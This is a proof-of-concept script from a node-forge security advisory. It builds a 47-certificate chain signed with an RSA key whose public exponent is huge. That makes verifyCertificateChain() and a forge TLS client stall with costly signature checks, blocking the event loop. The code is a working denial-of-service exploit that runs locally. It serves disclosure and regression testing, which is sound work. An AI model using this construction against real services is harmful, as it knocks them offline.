// Security Advisory PoC
//
// https://github.com/digitalbazaar/forge/security/advisories/GHSA-6jp5-wpxx-g65c
//
// Bhabani Sankar Das (@007bsd)
//
// Regression tests: tests/unit/x509.js ("signature checks of a chain").
//
// Run: node tests/pocs/ghsa-6jp5-wpxx-g65c.js

// node-forge: verifyCertificateChain() does one attacker-keyed RSA signature check per certificate in the
// chain before it learns that the chain is untrusted; nothing bounds the number of checks.
// Self-contained (node-forge only, own key, no network).
// Usage: see above
'use strict';
const forge = require('../..');
const pki = forge.pki; const BI = forge.jsbn.BigInteger;
console.log('node-forge ' + require('../../package.json').version);

// own key: p, q from a normal 3072-bit key pair; new e of 3071 bits, coprime with phi
const kp = pki.rsa.generateKeyPair({bits: 3072, e: 0x10001});
const p = kp.privateKey.p, q = kp.privateKey.q, n = kp.privateKey.n;
const phi = p.subtract(BI.ONE).multiply(q.subtract(BI.ONE));
let e;
do {
  e = new BI(forge.util.bytesToHex(forge.random.getBytesSync(384)), 16).shiftRight(1).setBit(3070).setBit(0);
} while(e.compareTo(n) >= 0 || !e.gcd(phi).equals(BI.ONE));
const d = e.modInverse(phi);
const priv = pki.setRsaPrivateKey(n, e, d, p, q, d.mod(p.subtract(BI.ONE)), d.mod(q.subtract(BI.ONE)), q.modInverse(p));
const pub = pki.setRsaPublicKey(n, e);
console.log('key: n ' + n.bitLength() + ' bits, e ' + e.bitLength() + ' bits');

function chain(N) {
  const out = [];
  for(let i = 0; i < N; ++i) {
    const c = pki.createCertificate();
    c.publicKey = pub; c.serialNumber = (1000 + i).toString(16);
    c.validity.notBefore = new Date(Date.now() - 86400e3); c.validity.notAfter = new Date(Date.now() + 86400e3);
    c.setSubject([{name: 'commonName', value: 'chain-' + i}]);
    c.setIssuer([{name: 'commonName', value: 'chain-' + (i < N - 1 ? i + 1 : i)}]);
    c.setExtensions(i === 0 ? [{name: 'subjectAltName', altNames: [{type: 2, value: 'localhost'}]}] :
      [{name: 'basicConstraints', cA: true, critical: true},
       {name: 'keyUsage', keyCertSign: true, cRLSign: true, critical: true}]);
    c.sign(priv, forge.md.sha256.create());
    out.push(pki.certificateToPem(c));
  }
  return out;
}
const pems47 = chain(47);

// A) direct API
for(const N of [1, 4, 16, 47]) {
  const pems = N === 47 ? pems47 : pems47.slice(47 - N).map((x, i, a) => x); // suffix of the 47-chain is a valid chain
  const certs = pems.map(x => pki.certificateFromPem(x));
  const der = pems.reduce((s, x) => s + forge.pem.decode(x)[0].body.length, 0);
  const t = Date.now(); let r;
  try { r = pki.verifyCertificateChain(pki.createCaStore([]), certs); } catch(x) { r = 'rejected: ' + x.message; }
  console.log('A) N=' + N + ' (' + der + ' DER bytes): ' + r + ' after ' + (Date.now() - t) + ' ms');
}

// B) TLS client, chain in one record (forge's reader accepts any 16-bit record length)
function coalesce(bytes) {
  const buf = Buffer.from(bytes, 'binary'); const recs = []; let off = 0;
  while(off + 5 <= buf.length) { const len = buf.readUInt16BE(off + 3); recs.push({type: buf[off], ver: buf.subarray(off + 1, off + 3), body: buf.subarray(off + 5, off + 5 + len)}); off += 5 + len; }
  const out = [];
  for(const r of recs) { const pr = out[out.length - 1];
    if(pr && pr.type === 22 && r.type === 22 && pr.body.length + r.body.length <= 65535) pr.body = Buffer.concat([pr.body, r.body]);
    else out.push({type: r.type, ver: r.ver, body: Buffer.from(r.body)}); }
  return Buffer.concat(out.map(r => { const h = Buffer.alloc(5); h[0] = r.type; r.ver.copy(h, 1); h.writeUInt16BE(r.body.length, 3); return Buffer.concat([h, r.body]); })).toString('binary');
}
let t0 = 0, done = false;
const server = forge.tls.createConnection({server: true,
  getCertificate: () => pems47, getPrivateKey: () => pki.privateKeyToPem(priv),
  tlsDataReady: c => { const dta = coalesce(c.tlsData.getBytes());
    setImmediate(() => { t0 = Date.now(); console.log('B) server flight ' + dta.length + ' bytes'); client.process(dta); }); },
  dataReady: () => {}, closed: () => {}, error: () => {}});
const client = forge.tls.createConnection({server: false, caStore: [], virtualHost: 'localhost',
  verify: (c, verified) => verified,
  connected: () => console.log('B) connected (unexpected)'),
  tlsDataReady: c => { const dta = c.tlsData.getBytes(); setImmediate(() => server.process(dta)); },
  dataReady: () => {}, closed: () => {},
  error: (c, x) => { if(!done) { done = true; console.log('B) client error "' + x.message + '" after ' + (Date.now() - t0) + ' ms (event loop blocked)'); } }});
client.handshake();
